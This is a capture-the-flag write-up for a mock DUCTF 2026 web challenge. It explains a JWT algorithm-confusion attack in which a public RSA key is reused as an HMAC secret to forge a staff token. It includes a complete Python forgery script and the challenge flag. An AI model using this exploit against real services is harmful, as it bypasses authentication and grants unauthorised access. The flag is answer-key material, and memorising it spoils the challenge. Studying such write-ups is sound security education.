===============================================================================
DUCTF 2026 Mock - Members Only Writeup
Category: Web
Points: 500
Author: ductf
===============================================================================

CHALLENGE DESCRIPTION:
----------------------
The registrar issues JWT visitor passes, while the staff room requires a pass
with staff privileges. The description hints that the public key used to verify
passes can be copied and misused as a signing seal.

FILES PROVIDED:
---------------
- `desc.txt`

SOLUTION:
---------

1. INITIAL RECONNAISSANCE

   The application provides a visitor pass at `POST /pass`. Its `pass` cookie
   is a JWT with this header and payload:

   ```json
   {"alg":"RS256","typ":"JWT","kid":"37167c92"}
   {"sub":"student","role":"visitor"}
   ```

   `robots.txt` disallows `/.well-known/`; requesting
   `/.well-known/jwks.json` reveals the RSA public JWK with the same `kid`.

2. FORGE A STAFF TOKEN

   The verifier accepts the JWT's user-controlled `alg` value. Change it from
   `RS256` to `HS256`, preserve the key ID, set `role` to `staff`, and calculate
   an HMAC-SHA256 signature using the published RSA public key in PEM format as
   the HMAC secret. This is RS256-to-HS256 algorithm confusion.

   ```python
   import base64
   import hashlib
   import hmac
   import json
   import requests
   from cryptography.hazmat.primitives import serialization
   from cryptography.hazmat.primitives.asymmetric import rsa

   BASE = "https://tokenforgery-10a352289372.inst.mock.ductf.com"

   def b64d(value):
       return base64.urlsafe_b64decode(value + "=" * (-len(value) % 4))

   def b64e(value):
       return base64.urlsafe_b64encode(value).rstrip(b"=")

   jwk = requests.get(f"{BASE}/.well-known/jwks.json").json()["keys"][0]
   public_key = rsa.RSAPublicNumbers(
       int.from_bytes(b64d(jwk["e"]), "big"),
       int.from_bytes(b64d(jwk["n"]), "big"),
   ).public_key()
   public_pem = public_key.public_bytes(
       serialization.Encoding.PEM,
       serialization.PublicFormat.SubjectPublicKeyInfo,
   )

   header = b64e(json.dumps({"alg": "HS256", "typ": "JWT", "kid": jwk["kid"]},
                            separators=(",", ":")).encode())
   payload = b64e(json.dumps({"sub": "student", "role": "staff"},
                             separators=(",", ":")).encode())
   signature = b64e(hmac.new(public_pem, header + b"." + payload,
                             hashlib.sha256).digest())
   token = (header + b"." + payload + b"." + signature).decode()

   response = requests.get(f"{BASE}/staff", cookies={"pass": token})
   print(response.text)
   ```

3. VERIFY

   Supplying the forged `pass` cookie to `/staff` returns HTTP 200 and prints
   the flag.

TOOLS USED:
-----------
- curl
- Python 3 with `requests` and `cryptography`

FLAG:
-----
DUCTF{tH3_r36is7r4r_4CcePt3d_4_Publ1c_se4l_PRes53D_a5_a_pR1v4t3_K3y}
